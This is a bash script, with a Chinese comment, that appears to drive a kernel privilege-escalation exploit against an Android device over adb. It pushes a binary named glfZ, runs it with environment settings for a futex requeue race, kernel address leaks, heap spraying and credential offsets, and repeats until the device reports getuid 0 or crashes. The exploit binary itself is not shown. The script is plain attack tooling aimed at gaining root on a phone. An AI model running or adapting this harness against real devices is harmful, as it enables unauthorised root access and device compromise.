#!/bin/bash
# 复现参考实现的 requeue-race 悬垂 + 全零 mirror
ADB="adb -s 192.168.31.142:5555"; BIN=${BIN:-/tmp/glf.n7}
ENVS="${ENVX:-G12_TEXT_BASE=0xffffff8008080000 G12_LEAK_X8=1 G12_LEAK_VERIFY=1 G12_W_TIMEOUT_MS=500 G12_RQ_DELAY_MS=20 G12_T1_BF=1 G12_STAMP_FX1=1 G12_FX1_CREDREL=0x4 G12_FX1_L0=1 G12_FX1_VERIFY=1 G12_FX1_LK_OFF=0xc0 G12_SPRAY_LOOP=3 G12_TRIG_N=1 G12_PARK_SPIN=1 G12_TASK_FROM_CUR=1 G12_R1ONLY=1 G12_R1_PC=0xdead0000000000cc G12_R1_RIGHT=0 G12_SKIP_TRIGGER=1 G12_SKIP_SLIDE=1 G12_MARK_SD=1 G12_FX4_VERIFY=1}"
wait_up(){ for i in $(seq 1 110); do timeout 8 $ADB connect 192.168.31.142:5555 >/dev/null 2>&1
  U=$(timeout 8 $ADB shell 'cut -d. -f1 /proc/uptime' 2>/dev/null|tr -d '\r'); [ -n "$U" ] && { echo "$U"; return 0; }; sleep 7; done; return 1; }
for a in $(seq 1 ${N:-4}); do
  U0=$(wait_up) || { echo "[$a] no device"; break; }
  timeout 30 $ADB shell 'rm -f /sdcard/gl_marks.txt' >/dev/null 2>&1
  timeout 90 $ADB push $BIN /data/local/tmp/glfZ >/dev/null 2>&1
  timeout 240 $ADB shell "cd /data/local/tmp && $ENVS timeout 150 ./glfZ root" 2>&1 | grep -aE "^\[x8\]|w_ret|futex returned" | head -3
  U1=""; for k in 1 2 3; do U1=$(timeout 6 $ADB shell 'cut -d. -f1 /proc/uptime' 2>/dev/null|tr -d '\r'); [ -n "$U1" ] && break; sleep 2; done
  M=$(timeout 15 $ADB shell 'cat /sdcard/gl_marks.txt 2>/dev/null' 2>/dev/null|tr -d '\r'|tr '\n' '|')
  G=$(echo "$M" | grep -o "fx4 getuid=[0-9]*" | head -1); W=$(echo "$M"|grep -o "w_ret=[-0-9]*"|head -1)
  V="CRASH"; [ -n "$U1" ] && [ "$U1" -gt "$U0" ] 2>/dev/null && V="ALIVE"
  echo "[$a] $V ${W:-no-wret} ${G:-no-getuid} U0=$U0 U1=$U1"
  case "$G" in "fx4 getuid=0") echo "[$a] *** CRITERION B ***"; break;; esac
  sleep 8
done
